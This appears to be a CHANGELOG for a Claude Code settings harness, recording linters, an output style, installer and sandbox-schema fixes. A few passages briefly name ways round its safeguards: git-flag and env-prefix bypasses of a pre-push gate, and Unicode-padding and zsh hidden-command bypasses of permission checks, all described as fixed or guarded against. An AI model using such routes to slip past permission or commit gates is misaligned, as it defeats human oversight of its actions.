The trigger is the load-bearing half — a marker naming a ceiling but no trigger is how a deferral quietly becomes permanent, since nobody knows what would make it worth fixing. `bun run lint:shortcuts` errors on a missing `upgrade:` line and warns on a missing `ceiling:`; it is wired into CI. `/audit` gains a fifth mode, **debt**, which collects every marker into one ledger with no-trigger entries listed first. Convention and ledger adapted from [dietrichgebert/ponytail](https://github.com/DietrichGebert/ponytail).

Two details that are easy to get wrong. The marker must be the first thing on its line: the linter's own source contains the marker text inside regex literals, and an unanchored pattern reports the linter as its own debt (there is a regression test for exactly this). And `SHORTCUT:` is explicitly carved out of AGENTS.md's "TODO Comments Are Instructions" rule — implementing one on sight is the over-build the ladder exists to prevent, so it comes out only once its trigger has fired.

**No savings against a run that never happened.** New rule in both `AGENTS.md` and `CLAUDE-FULL.md` — duplicated deliberately, since Claude Code never loads AGENTS.md and a rule living only there reaches no session or subagent. Report a delta only between two things that were both measured. "Saved ~400 lines", "cut token use 60%", "3× faster" are unknowable when the unoptimized version was never written: there is no baseline to subtract from, so the number is invented however plausible it looks. Count what exists (lines deleted in this diff, a benchmark run twice) and label any genuine extrapolation `est.`. This bites hardest on figures that flatter the work, which are the easiest to fabricate and the least likely to be checked.

**Three files carried a version; nothing checked two of them.** `src/setup.ts` is the documented source of truth, and a test already pinned `.claude-plugin/plugin.json` to it — added after that file sat at 8.1.0 for two major versions. `package.json` had no such test and had drifted to 13.4.3 across three releases; the CHANGELOG's top heading had none either. Both are now covered by the same `installerVersion()` helper in `tests/plugin-manifest.test.ts`, verified by deliberately desyncing `package.json` and watching it fail rather than by observing it pass.

**Skill descriptions now read as one index.** Four skills had drifted off the house convention — `retro`, `strategist`, and `plan-ceo-review` used `description: |` block scalars rendering as bullet lists, and `tldr` used "Use for". The Skill selector reads every description each turn and a human skims the same list in MANUAL.md; one entry as a bullet list and the next 37 as sentences makes the index unskimmable and buries the trigger phrases. All four rewritten to `<what it does>. Triggers "a", "b".`, and `lint:skills` gained two rules so they can't drift back: a multi-line description is an error, and trigger language that isn't the literal `Triggers` is a warning.

The first casualty of the new honesty rule was our own copy. `/tldr` claimed "~95% fewer tokens than reading raw files" in three places with no benchmark behind it anywhere in the repo. Replaced with a description of what the tool actually returns plus a note on how to measure it yourself — a savings number we never ran is exactly what the rule forbids, and shipping the rule while keeping the number would have been the wrong lesson.

**The docs advertised a command catalog; the product is a description matcher.** MANUAL.md opened by saying *"You don't need to memorize this — just describe what you want"*, and the README then listed 38 skills by name, so a new user reasonably concluded there were 38 commands to learn. The catalog framing won because it was louder, and that was the whole learning curve.

Three fixes, no behavior change. MANUAL's install-tier tables moved from the first 60 lines down to `## Install Tiers (Light vs Full)` near the end — anyone reading the manual has already installed. The Quickstart now leads with "there is nothing to memorize" and a 13-row *you say → what runs* table. The README gained an **After installing** section that shows four sentences you can type instead of a feature list, and its skills bullet describes how skills fire rather than naming them.

The table's middle rows do the load-bearing work: nine skills look at code and tell you something, and each description explains its own boundary well enough for the model to route correctly, but you only learn the boundaries by reading all nine. One line now separates them by the question being asked — `/review` reads your diff, `/proof-of-work` proves it green, `/verify` breaks a claim, `/qa` looks at pixels, `/triage` handles code you didn't write, `/audit` sweeps the repo.

Also repaired two broken anchors, one created by the section move and one that predated it (`#whats-on` never matched its heading). A one-off sweep confirms 0 broken intra-repo anchors across 125 markdown files.

**`bun run lint:links` stops link rot.** Section renames are silent: moving MANUAL's "Light vs Full" heading broke a link in `docs/install.md` with no error anywhere, and a `#whats-on` link had never matched its heading at all. Both were found by hand. The linter now validates every intra-repo markdown link — relative file targets must exist, `#anchors` must slug to a real heading — reimplementing GitHub's slug rules including the `-1` suffix on duplicate headings. External URLs are never fetched. Wired into CI alongside the other linters; 41 links across 128 files, currently clean.

Its own first run reported two false positives, both the same bug: it stripped fenced code blocks but not inline code spans, so prose *quoting* a link as an example was validated as a real one. One of the two was a CHANGELOG entry describing a past `[^)]*` URL-matching bug — the matcher reproduced the very bug the text documented. Both shapes are now regression tests, and the linter was verified by deliberately breaking a real anchor and watching CI-equivalent output fail, not by observing a green run on an already-clean tree.

The prompting ideas from all three upstream repos were already absorbed — i-have-adhd's output shaping into `output-styles/darkroom.md`, ponytail's ladder into `AGENTS.md`, caveman rejected for overcorrecting the register. What this release takes is the part that was skipped: their measurement discipline.

## [13.6.2] — 2026-08-06

**Everyone was silently on context7's lower tier.** cc-settings ships context7 as the keyless stdio transport (`bunx -y @upstash/context7-mcp`), and context7 documents a free API key as what "unlocks higher rate limits and use your private repositories". Nothing anywhere said so, so every install sat on the worse tier by default.

This surfaced backwards. A maintainer's machine had a hand-configured hosted entry with a key, which the installer correctly preserved and reported as *"your copy is in use — cc-settings' version not applied"*. That message names a divergence but not its direction, so the better setup read as drift to clean up — and briefly got cleaned up.

The install summary now prints one line when our keyless entry is the one actually running:

```
context7 is running keyless (lower rate limits).
Higher limits + private repos: bunx ctx7 setup --claude --mcp
Free key: context7.com/dashboard
```

It points at `ctx7 setup`, which context7 maintains and which does its own OAuth, key generation, and config write. cc-settings never reads, writes, stores, or prints a key. Two reasons it hints rather than running anything: the repo has no precedent for an interactive or OAuth third-party handoff — every child-process spawn in `packages.ts`, `pinned-tools.ts`, `schedule.ts`, and `git.ts` passes `stdin: "ignore"` precisely so setup can never block — and the auth contract is context7's to own (their README documents `Authorization: Bearer` while a working local config used a `CONTEXT7_API_KEY` header; guessing between them is not our job). The precedent copied is `cli-preflight.ts`: detect, print the command, never run it, never block.

Detection reuses a signal that already existed — `installMcpToClaudeJson` returns the shipped server names a user definition shadowed, which `showSummary` already renders. No new file reads, no `~/.claude.json` parsing, no sentinel state, and no suppression flag: the hint disappears by itself once you replace the entry, the same way a `cli-preflight` warning disappears once you install `rg`. New pure `shouldHintContext7()` in `src/lib/install-display.ts`, unit-tested across five cases; the load-bearing one is that a user running their own entry is never nudged.

The condition is deliberately "our shipped entry is live", not "no API key present" — cross-model review flagged the gap, and the narrower behavior is the intended one. A hand-written keyless entry also silences the hint, because inspecting an entry for auth markers would mean picking between `Authorization: Bearer` and a `CONTEXT7_API_KEY` header, and that contract belongs to context7. The reminder targets the default nobody chose.

## [13.6.1] — 2026-08-06

Cross-model review of 13.6.0 (OpenAI Codex against the pushed commit) returned five findings. All five verified real; all five fixed. Two are worth reading.

**`--rollback` could delete a personal output style — the third instance of one bug.** 13.6.0 narrowed two destructive paths around the shared `output-styles/` directory and missed a third: `managedRestoreAllowset` builds its allowlist from `MANAGED_TOP_LEVEL_PATHS[].rel`, so rollback treated the directory as a wholly-owned unit and deleted-then-restored it, losing any style written since the last backup. The deeper problem was that "which files do we own in here" existed as **three** separate expressions — a regex in `install-fs.ts`, a lookup map in `light-profile.ts`, and nothing at all in `install-cmds.ts`. A `ownedFiles` field on `ManagedTopLevelEntry` is now the single source, the cleanup glob is *derived* from that same array so the two cannot drift, and rollback restores shared dirs file-by-file. `tests/output-style-preserve.test.ts` now pins all three paths (install, full→light downgrade, rollback), each verified red first.

The extraction also broke an import cycle it would otherwise have created: `install-fs.ts` already imported `light-profile.ts`, so having `light-profile.ts` import back for the shared fact made the two mutually dependent, resolvable only by hoisting. The data has no dependencies of its own, so it now lives in `src/lib/managed-paths.ts` and both import downward.

**The register rules were mirrored into a file Claude Code never loads.** 13.6.0 stated that an output style doesn't reach subagents (true) and therefore mirrored the register rules into `AGENTS.md` (useless). Per [the subagent docs](https://code.claude.com/docs/en/sub-agents#what-loads-at-startup), a non-fork subagent inherits *every level of the CLAUDE.md hierarchy* including `~/.claude/CLAUDE.md`, and `AGENTS.md` is auto-loaded at no scope whatsoever — it is only read when something instructs the model to read it. The register block now lives in `CLAUDE.md`, carrying a comment explaining why it must not be deduplicated back into the style. `AGENTS.md` keeps a copy, correctly labeled as the portable one for Codex, Cursor, and humans. Built-in `Explore` and `Plan` skip CLAUDE.md as well, which is why the `implementer` briefing contract already requires restating critical rules in the delegation prompt.

**`whats-on` accuracy, three fixes.** It claimed `AGENTS.md` was "always injected, every turn" (it is not). It called all of `rules/` path-conditioned, when a rule file *without* `paths:` frontmatter loads every turn — `rules/README.md` is one, and it had been silently costing context. It resolved an output style by filename, so the shipped `darkroom.md` only matched `outputStyle: "Darkroom"` on case-insensitive filesystems and would have false-warned on Linux; resolution now parses each style's frontmatter `name`. The report also no longer claims to describe "this session" from user-scope data alone — it says so plainly and names the scopes that can override it, flagging a project-level `.claude/settings.json` when one is present.

**`bun run whats-on` needed the repo checkout.** Most people install cc-settings and never keep the clone. `docs/whats-on.md` now leads with `bun ~/.claude/src/scripts/whats-on.ts`, which works from an install alone.

## [13.6.0] — 2026-08-06

**The `Darkroom` output style, default on.** Response-style rules move out of `CLAUDE-FULL.md` and into `output-styles/darkroom.md`, installed to `~/.claude/output-styles/` and selected by `"outputStyle": "Darkroom"`. The placement was the bug, not the rules: a `CLAUDE.md` instruction is delivered as a user message *after* the system prompt, so it competes with the system prompt and decays over a few turns. An output style **is** part of the system prompt, and Claude Code re-issues adherence reminders for it mid-conversation. Same rules, a delivery mechanism that doesn't wear off. Prompted by a 2026-08-06 #agentic-development thread where two engineers independently reported Opus 5's prose as "barely readable" and a hand-written `communication_style.md` "works for 1 to 2 turns before reverting back to gibberish."

The style carries two independent rule sets:

- **Register** (new) — subject first, no stacked modifiers in front of the noun, no coined terms for things that already have names, identifiers only when pointing at code, jargon defined inline on first use, effect before mechanism. It targets *comprehension*, never word count, and says so explicitly: length is not the target and clipping sentences is forbidden. This is deliberate. Every brevity-targeting fix the team tried first — `/caveman`, `/talk-normal`, `/tldr`, [ayghri/i-have-adhd](https://github.com/ayghri/i-have-adhd) — overcorrected into a register that was shorter and no clearer, which is the failure [aihero.dev/skills-wait-what](https://www.aihero.dev/skills-wait-what) names: instructing on output characteristics produces "a caveman register that is shorter and no clearer."
- **Shape** — the former "Action-First Output (always on)" rules, moved unchanged (adapted from ayghri/i-have-adhd, MIT).

Two limits are documented rather than papered over. An output style applies to the **main conversation only** — a subagent runs its own system prompt (a `/fork` is the exception, it inherits the parent's). What a subagent *does* inherit is the CLAUDE.md hierarchy, so the register rules are duplicated into `CLAUDE.md` as the copy delegated work actually reads, with a comment saying not to dedupe it. `AGENTS.md` carries a third copy for Codex, Cursor, and humans; Claude Code never auto-loads it. And an output style loads **once per session**: changing it takes effect after `/clear` or a new session. `CLAUDE-FULL.md` keeps a pointer explaining both, plus the one genuinely cc-settings-specific escalation that isn't voice (the three-strikes `model: "fable"` subagent pivot). To opt out: `/config` → Output style → Default, or set your own `outputStyle` — user scope beats the shipped value.

**`bun run whats-on` — the adoption blocker was legibility, not features.** From the same thread: *"i don't know what cc settings ships either, that's why i'm not using it"* — said by an engineer who has never installed it, while an engineer who has, asked the same question, answered *"yes, afaik aha"*. `bun src/setup.ts --status` already existed but answers a different question: install health, presence counts, version drift. Counts do not tell anyone what the thing is doing to their session. The new report is effect-oriented — output style in effect, which instruction files are genuinely always-on versus path-conditioned, model and effort, every wired hook with its own leading comment as the description, then skill/agent/MCP/permission inventory — and every section carries its off-switch. Hook descriptions are read from each script's own file comment, never invented; a script with no comment prints its basename alone. `--json` emits the same data. It is read-only and cannot crash on a settings file it doesn't fully model.

**A data-loss bug caught before it shipped — on both destructive paths.** `~/.claude/output-styles/` is not a directory cc-settings owns. It is a directory it *shares* with the user, because Claude Code's own `/config` picker tells people to hand-write styles at exactly that path. Every other managed dir (`agents`, `rules`, `profiles`, `docs`) is cc-settings content end to end, and both destructive paths are written for that assumption:

1. `cleanOldConfig` — the first cut registered `output-styles` in `MANAGED_TOP_LEVEL_PATHS` with the usual broad `\.md$` glob, and `removeGlob` deletes *every* matching file in the directory. Now scoped to `/^darkroom\.md$/`.
2. `lightProfilePruneTargets` — a full→light downgrade `rm -rf`s each full-only dir, and `output-styles` had just become one. New `SHARED_DIR_OWNED_FILES` map prunes only the shipped file, leaving the directory and its other contents alone.

Either one would have deleted a personal output style — the exact artifact the people who prompted this release are hand-writing right now. `tests/output-style-preserve.test.ts` pins both end-to-end (install → hand-write a foreign style → re-install / downgrade → assert the foreign style survives with its content intact, and ours is refreshed or removed as the profile requires). Both tests were verified **red** against the unscoped versions before landing; a regression test that never failed proves nothing.

**Sandbox credential masking — a schema gap that rejected valid configs.** `sandbox.credentials` modeled `mode` as `z.enum(["deny"])`, so any settings file using `"mode": "mask"` failed `Settings.safeParse` outright. `mask` shipped upstream for env vars in 2.1.199 and for files in 2.1.221; both were missed. Now modeled in full: `CredentialMode` (`deny` | `mask`), plus `extract`, `injectHosts`, `onExtractNoMatch`, `maskDuplicates` on files and `injectHosts` on env vars. Chasing it surfaced a worse one — the nested `network`, `filesystem`, and `credentials` objects were strict `z.object`s, which in zod *strip* unknown keys rather than erroring, and `network.allowedDomains` (the most-used sandbox key of all) had never been modeled and was being silently dropped on every parse. All three are now `z.looseObject`, and `allowedDomains`, `allowManagedDomainsOnly`, `tlsTerminate`, and `allowPlaintextInject` are modeled explicitly. Verified by round-tripping the documented `~/.config/gh/hosts.yml` mask example and asserting nothing is stripped.

**Claude Code 2.1.220 → 2.1.223 sync.**

- **Adopted:** the credential-masking surface above; three env vars tracked in the manifest (`CLAUDE_CODE_DISABLE_UNKNOWN_MODEL_WINDOW_ENFORCEMENT`, new in 2.1.223; `CLAUDE_CODE_RESUME_INTERRUPTED_TURN`, never tracked; `CLAUDE_CODE_DISABLE_1M_CONTEXT`, whose semantics changed — it now holds *every* Claude model with a native 1M window to 200K via auto-compaction rather than a fixed list, which matters here because the shipped default model is 1M-native Opus 5). `blockedMarketplaces` / `strictKnownMarketplaces` accept `"owner/*"` org wildcards as of 2.1.223 (no schema change needed — documented in the comments and settings reference).
- **Docs corrected:** native `/review` is now an alias of `/code-review` (2.1.223), so `skills/review/SKILL.md`'s "distinct from native /review which inspects open PRs" was false and is fixed, along with three stale `MANUAL.md` passages. `/code-review` with no effort level now reuses the last level typed.
- **Verified, not adopted:** 2.1.223 fixed a Bash permission bypass via tab/invisible-Unicode padding and 2.1.221 fixed zsh executing hidden commands in `[[ ]]` conditionals. Both were checked against our `permissions:check` dry-runner: it never spawns a shell (the only `exec` in the file is `RegExp.exec`) and has no display-vs-execute split, and it does no Unicode normalization — a padded command simply fails to match an allow rule and falls through to `ask`. It fails closed; no change needed.
- **Skipped:** ultraplan's removal (2.1.222) — zero references in cc-settings, confirmed by grep. ~55 other entries with no cc-settings surface.

**Known gap, unchanged:** `sandbox.filesystem.denyRead` / `denyWrite` are referenced in comments and docs but still not modeled as explicit fields. Now that `filesystem` is loose they round-trip correctly instead of being stripped, so this is a documentation-completeness gap rather than a correctness one.

## [13.5.0] — 2026-08-04

**Reading diffs** — `/review-batch` and `/review` now present agent diffs as *reading diffs*: the real `git diff` abridged by remove/fold/elide operations against verbatim lines, never a prose-only summary (prose can lie by omission; a diff can't). Re-entry cards carry one for any change past ~40 changed lines; `/review` walks one past ~200. Two rules exist specifically because the diff author is an untrusted agent: moves get symmetric treatment with `(unchanged)` earned by actually comparing both sides, and every reading diff closes with a dropped-content accounting line that never silences dependency changes — new packages, changed import targets, and lockfile version/integrity bumps all get named, and a lockfile change with no matching manifest change is a finding, not noise. Protocol adapted from [boldsoftware/meat](https://github.com/boldsoftware/meat) (Apache-2.0).

**Known-vendor hook trust** — the hook auditor's `KNOWN_VENDOR_HOOK_PATTERNS`: third-party integrations whose settings.json hook commands are fully specified inline can classify as trusted via an exact-anchored template match — the template match *is* the content verification, since there's no file on disk to drift. First entry: the six hooks Programa.app installs, which previously flagged unknown on every audit run (alarm fatigue on the one report that must stay readable). The only variable part is an explicit alternation of the six verified event names — no open token classes — and malware signatures still run first and always win. Hardened per security review + Codex cross-review: newline-anchor regression tests, and a CI-enforced shape contract over the bank (flagless, `^...$`-anchored, no bare wildcard dots) so a future "just another regex line" vendor entry can't silently regress the property. A vendor shipping a new hook event reappears as unknown until the alternation is deliberately extended — that re-review is the point.

**README rewritten as a capability summary** — one question answered: what cc-settings adds on top of vanilla Claude Code. Install mechanics moved to `docs/install.md`; the advisory → gate → measurement loop (13.3.0's "The flow" README section) moved to `docs/the-flow.md`. Cross-model review of the restructure caught four long-standing factual errors, now fixed: rule count is 10 (the index was being counted), hook wiring is 17 event types / 34 command bindings, the MCP fragment lands in `~/.claude.json` (not composed into settings.json), and the destructive-command gate is the permissions deny-list with safety-net as fail-open defense-in-depth — the old text inverted that (SECURITY.md is the authority).

## [13.4.3] — 2026-08-03

Follow-up bug from the sonor → sondeo → farolero rename churn: each rename left the *previous* hook file's settings.json entry behind as an "unrecognized" user extra, since the merger has no way to know the old and new commands are the same hook renamed — so it pointed at a `.ts` file cc-settings no longer ships, and every `git commit` spewed `Module not found` PreToolUse errors. The installer now prunes any existing hook entry whose command references a `~/.claude/src/{scripts,hooks}/*.ts` file that the source tree being installed doesn't ship — genuinely custom hooks (raw shell commands, scripts anywhere else on disk) are untouched. Fixes the noise for anyone who installed 13.4.0–13.4.2; no other behavior change.

## [13.4.2] — 2026-08-03

npm's similarity filter also rejected sondeo. The final name, validated against the live registry via a published name-reservation stub, is [farolero](https://github.com/darkroomengineering/farolero) (Spanish: the lamplighter). The 13.4.1 glue below is renamed to match — no behavior change.

- `pre-commit-sondeo.ts` → `pre-commit-farolero.ts` (hook file, functions, dependency check, marker string, spawned binary).
- `/triage`'s sondeo sweep step is now the farolero sweep, same behavior.

## [13.4.1] — 2026-08-03 (renamed to farolero in 13.4.2)

The sibling project renamed itself from sonor to [sondeo](https://github.com/darkroomengineering/sondeo) after npm rejected "sonor" as too similar to existing packages (sonner, hono, color, sinon). The 13.4.0 glue below is renamed to match — no behavior change.

- `pre-commit-sonor.ts` → `pre-commit-sondeo.ts` (hook file, functions, dependency check, marker string, spawned binary).
- `/triage`'s sonor sweep step is now the sondeo sweep, same behavior.

## [13.4.0] — 2026-08-03 (renamed to sondeo in 13.4.1)

The cc-settings side of the [sonor](https://github.com/darkroomengineering/sonor) glue (sonor issue #5, item 4) — the part that has to live here since sonor itself must work with zero Claude Code assumptions.

- New `pre-commit-sonor.ts` PreToolUse hook: on `git commit*`, if the target repo has sonor as a dependency and installed, runs `sonor ratchet --changed` and blocks on a red gate. Skips silently when sonor isn't a dependency, isn't installed, or its own git hooks are already active for the repo (the `sonor-managed` marker on `core.hooksPath`/`.git/hooks/pre-commit`) — this hook is a fallback for repos that declared sonor but never ran `sonor install-hooks`, not a replacement for sonor's own commit-time and CI enforcement. Fail-open on every operational failure (missing binary, spawn error, timeout, sonor's own exit-2 code); only a genuine ratchet exit 1 blocks.
- `/triage` gains a sonor sweep step: when the repo under triage has sonor installed, `sonor report --json` folds into the ranked findings (`byRule` counts, `byArea` hotspots, the `baseline` object as a ready-to-commit adoption path). Repos without sonor get a one-line adoption note instead — the read-only guardrail on external repos still applies, nothing gets installed on a client's behalf.

## [13.3.0] — 2026-08-03

The advisory → gate → measure loop, extracted from a Slack-thread insight (ratchet tests beat prose guardrails because "advisory output is ignorable; a non-zero exit is not") and applied across the harness. The README's new "The flow" section is the map.

**Ratchets (gates):**

- The 40-skill soft cap is now `SKILL_COUNT_BASELINE` — an error in *both* directions, so adding a skill without consolidating fails, and removing one fails until the baseline is lowered and committed. Every movement of the number lands in git with a reviewer. Lowered 39 → 38 in this release by the `/audit` merge below.
- `noExplicitAny` flipped warn → error (zero violations existed; the door is just closed now).
- `git push` is gated on the full proof battery (typecheck + tests + lint) via the new `pre-push-proof` hook — repos that push straight to main never hit the PR-time gate, so tsc-at-commit was their only local gate. Matcher hardened against `git -C`/`command`/env-prefix bypasses, token-exact `--dry-run`/`-n`/`--help` exemptions, quote-aware segment splitting.

**Escalation advisory (advisory):**

- When the same tool+error signature fails 3× in a session, the next prompt suggests a scoped `Agent(implementer, <slice>, model: "fable")` pass instead of another retry — model-aware (Fable sessions get a fresh-context suggestion instead), quota-gated (silent at elevated/critical so it never contradicts quota-steer), once per signature, 10-min debounce. Error samples are redacted-then-bounded before storage (truncate-first leaked credential prefixes past `redactSecrets`' minimum-length patterns — caught by security review, fixed on all three sinks), session ids validated before filename use, injected samples labeled as data.

**Telemetry (measurement):**

- Fired-vs-acted telemetry for both the escalation advisory and the delegation nudge: `bun run escalate:stats [--days N]`, per-advisory act-rates, structurally ≤ 100% (reader-side dedupe absorbs the marker race and write-ordering skew). `/retro` reports the act-rate weekly. `claude-audit` gains a gate-firings section reading `safety-net.log` (reasons only, never commands). The act-rate is the evidence gate for any future promotion of an advisory to a gate.

**Hook delivery (probe-verified fix):**

- A headless marker probe against 2.1.220 proved plain stdout from hooks on tool events never reaches the model, and `async: true` does not prevent envelope injection — the docs had both backwards. Six silently-dead advisories converted to the `additionalContext` envelope: post-edit-tsc (now bounded to 20 diagnostic lines), cwd-changed, check-docs-before-install, post-edit's review banner, post-failure's repeated-failure hint, pre-edit-validate's warnings. `docs/hooks-reference.md` now carries the probe matrix with honest scope (PreToolUse/PostToolUse verified; PostToolUseFailure/CwdChanged unprobed).

**Skills:**

- `/nuclear-review` + `/adversarial-audit` merged into `/audit` (four modes: maintainability / codebase / docs / process). The bare phrase "audit the codebase" was lexically ambiguous between them; the merged skill owns it and asks one disambiguating question when the phrasing doesn't pin a mode. Both retired names tombstoned so existing installs prune them.

Sibling repo: [sonor](https://github.com/darkroomengineering/sonor) created — the ratchet pattern as a standalone dev-dependency for client repos (any harness, any model), with the two-mode design (report to triage, ratchet to hold) in its README and first five issues.

## [13.2.2] — 2026-07-31

The install summary counted every skill directory under `~/.claude/skills/`, so a machine with plugin or third-party skills alongside cc-settings' own printed `skills/ (41)` under the heading "Installed" when cc-settings had installed 39. It now counts only the skills it ships.

Tombstones are excluded from the other direction: `MANAGED_SKILLS` includes retired names the installer *deletes*, and counting a directory it just removed would be worse than counting one it never wrote. The count is against `ACTIVE_SKILLS`.

## [13.2.1] — 2026-07-31

Dropped the `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH` pin. It was set to `2` in v12.6.0 to loosen Claude Code's default of 1, so `maestro` and `deslopper` could still fan out when invoked as subagents. Upstream 2.1.219 raised its own default to 3, which turned the identical pin into a restriction. Installs now inherit whatever upstream defaults to.

Removing it from `config/` alone would only have fixed new installs. `env` merges as a union with the user winning every conflict, so a key cc-settings stops shipping survives on every existing machine forever — new installs would get depth 3 while everyone who installed since 22 July stayed frozen at 2, with nothing to explain the difference.

So env now has the same retirement mechanism permissions and hook commands already had: `DEPRECATED_ENV_KEYS`. A key listed there is dropped from an existing `settings.json` unless the team config still ships it, which means re-adding a retired key later is a one-line config change rather than an edit in two places. The install prints what it pruned.

The tradeoff matches the two existing registries: someone who set the same variable by hand loses their value. That is acceptable for a key we chose for them and wrong for anything we never wrote, so only exact keys cc-settings itself shipped belong in the list.

## [13.2.0] — 2026-07-31

Sync with Claude Code 2.1.220 (from 2.1.217).

**Adopted:**

- `sandbox.network.strictAllowlist` (2.1.219) — denies hosts that aren't on the allowlist outright instead of prompting, turning the allowlist from advisory into enforcing. `src/schemas/settings.ts`, `docs/settings-reference.md`.
- `DirectoryAdded` hook event (2.1.219) — fires after `/add-dir` or the SDK's `register_repo_root` adds a working directory mid-session. Thirtieth event. `src/schemas/hooks.ts`, and the manifest's `knownHookEvents`, which the scanner does diff, so this was a real gap rather than a documentation one.
- `workflowSizeGuideline` (2.1.219) — advisory ceiling on how many agents a dynamic workflow spawns, defaulting to `"medium"` (under 15). Typed as a bare string, not an enum: the changelog names the default but never lists the accepted values, and a closed set would reject a real one. `src/schemas/settings.ts`, `docs/settings-reference.md`.

Both settings keys already parsed before this, since the top-level schema is loose and `sandbox.network` is a plain object that strips unknowns. What was missing is the emitted JSON Schema that drives IDE autocomplete for `settings.json`.

**Documented, no code change:**

- Skills with `context: fork` now run in the background by default (2.1.218). That covers 23 of the 39 skills here, so most of the library changed execution model in a patch release: the result arrives as a task notification rather than streaming inline. `docs/frontmatter-reference.md`, `docs/skill-authoring.md`, `skills/README.md`.
- Subagent nesting depth default went from 1 to 3 (2.1.219). `docs/agent-models.md`, `docs/settings-reference.md`.
- Dynamic workflows default to a medium size guideline (2.1.219). `skills/orchestrate`, `skills/nuclear-review`.
- `/code-review` runs as a background subagent, and `/ultrareview` argument handling is fixed (2.1.218). `MANUAL.md`.

**Worth a decision:** `config/10-core.json` pins `CLAUDE_CODE_MAX_SUBAGENT_SPAWN_DEPTH` to `2`. That used to loosen upstream's default of 1; upstream now defaults to 3, so the same pin is a restriction. Documented as-is rather than changed, since whether `maestro` and `deslopper` should get the extra depth is a behavior call.

Opus 5 becoming the default Opus model was a no-op here — `config/10-core.json` already pinned `claude-opus-5`. The rest of the three releases was TUI, vim, screen-reader, Windows-path, Bedrock, and gateway fixes with no cc-settings surface.

Separately, `docs/frontmatter-reference.md`'s skill table was missing `triage` and `adhd`, so its category counts summed to 38 rather than 39. Corrected while fixing the fork count.

## [13.1.2] — 2026-07-31

The remaining four fixture git helpers now throw instead of discarding exit codes. A failed `git commit` in `handoff`, `checkpoint`, `context-continuity-gaps`, or `session-continuity` used to leave a repo with no history and let the test pass anyway — which is how yesterday's signing incident stayed invisible in three of the six suites that had it.

Errors carry the command, the repo path, and the captured stderr, matching the helper `auto-update-script.test.ts` has always had. That meant switching `stderr: "ignore"` to `"pipe"`; an error reading only "git failed" would leave the next person debugging a red suite with no cause, which was the actual problem.

No test broke. With v13.1.1's isolation in place the fixture commits all succeed, so nothing was still passing on a broken fixture. All 26 call sites across the four files were checked for a git command that legitimately expects to fail — there are none, so no opt-out was needed.

## [13.1.1] — 2026-07-31

Test fixtures no longer inherit your global git config. Six suites create throwaway repos in the temp dir and commit into them, and those commits picked up whatever `~/.gitconfig` said — so on a machine that signs commits through 1Password, a screen lock mid-run was enough to fail four tests for reasons unrelated to the code. CI never saw it, because CI has no signing configured. Every fixture git call and every subprocess spawned under test now runs with `GIT_CONFIG_GLOBAL` and `GIT_CONFIG_SYSTEM` pointed at `/dev/null`.

Signing was just the instance that surfaced. The same leak applied to `core.hooksPath`, `commit.template`, aliases, and `init.templateDir`.

Three of the six suites had been passing on quietly broken fixtures. Their `git()` helpers discard exit codes, so a failed commit left a repo with no history and the tests passed anyway — they never asserted on it. The count of assertions actually executed across these files goes from 259 to 272 with the fix in place, under a config that breaks signing.

`scripts-smoke.test.ts` had already worked this out and disabled `commit.gpgsign` and `core.hooksPath` by hand; it now uses the same mechanism as everything else. Its `core.autocrlf false` stays — that guards a real Windows-runner CRLF bug, and nulling the global config does not cover a per-repo setting.

## [13.1.0] — 2026-07-31

Each install now records what it wrote to `settings.json`, in `~/.claude/.cc-settings-baseline.json`. Nothing reads it yet — that is the point.

`settings-merge.ts` has no record of what cc-settings installed last time, so it reconstructs that from hand-maintained regex registries: twelve patterns that answer "is this rule in the user's file a leftover of ours, or something they typed?" Recording the real answer costs one write per install and means the data will already have history behind it if the merge is ever taught to use it.

The full three-way merge was declined because it would still need the migration registries. The baseline is written by the new code, so the first run on every existing machine has none and must reproduce today's behavior exactly, which requires today's logic to still be there. Restored backups, rollbacks, and hand-deleted baselines land a current machine back in that same case permanently. So the change would have added a parallel merge path to the file that protects hand-edited user settings, kept all twelve patterns anyway, and bought a marginal reduction in future one-line regex additions — of which there have been four in two and a half months.

The baseline lives in its own file rather than the version sentinel: it is ~15KB, and the sentinel is parsed by a hook on every session start.

## [13.0.6] — 2026-07-31

Cleanup from the audit's smaller notes.

`project-init.ts` wrote three AI-tool pointer files through three functions that were byte-identical apart from the filename. One `createPointerFile(dir, relPath, body)` now covers all three — using `dirname()` for the mkdir, so it is a no-op for the flat `.cursorrules`/`.windsurfrules` and still creates `.github/` for Copilot. The bytes written are unchanged, verified by hashing all three outputs before and after.

`getProjectName()` existed twice, in `checkpoint.ts` and `handoff.ts`, with a comment in the latter admitting the mirror. It lives in `git.ts` now beside the other small git wrappers. Deleting the local copy left two orphaned imports in `checkpoint.ts`, so this nets out roughly even on line count rather than the win it looked like.

`quota-steer.ts` reads stdin and throws the result away, which reads as dead code and is not — the payload carries the whole prompt, and a long one exceeds the pipe buffer, so exiting without draining would leave the dispatcher blocked on its write. Now says so, because the next person to see it would have deleted it.

`MultiEdit` is gone from the manifest's `knownBuiltinTools`; Claude Code removed that tool and `settings-merge.ts` already prunes its permission rules as dead syntax. Nothing reads the list programmatically, and no hook matcher references it.

## [13.0.5] — 2026-07-31

The session ledger stopped reading itself on every tool batch. `trimLedger` runs after each append to enforce the 4000-line cap, and it was reading the whole file each time just to count lines — so every batch in a session paid a full read of a file that grows all session long. It now checks the size first: a file too small to possibly hold 4000 lines is ruled out by `stat` alone, and the read never happens.

That also shrinks a race it does not fully close. Two hook processes append to one session's ledger — PostToolBatch and PostToolUseFailure — and the trim is a read-modify-write, so an append landing between the read and the write is lost to the overwrite. The window now opens only on the rare batch that actually trims instead of on every batch. The residual loss is a few lines of a deliberately bounded, lossy digest; a lock would make every append pay a file lease to protect data whose whole contract is that it can be lossy.

`trimLedger` was also the one export in that module with no direct test. It has eight now, covering the cap, that the newest lines are the ones kept, JSONL validity, idempotence, a missing file, and that the new size gate never skips a trim that was genuinely due — the failure mode that would otherwise be invisible until a disk filled.

## [13.0.4] — 2026-07-31

Seven state-file readers each restated the same contract: read JSON, validate it against a zod schema, and degrade to a safe default if either step fails. `readValidatedState` in `hook-runtime.ts` now holds that contract once, and every one of the seven call sites got shorter.

The two that mattered most were in `hooks-fingerprint.ts`, which reads the hook fingerprint the supply-chain check compares against. Both had hand-rolled the whole thing — an `existsSync` pre-check, a try/catch, a `JSON.parse`, and a `safeParse` — and both collapsed to a single call. A future change to how a corrupt state file is handled, like logging it instead of silently falling back, is now one edit rather than seven.

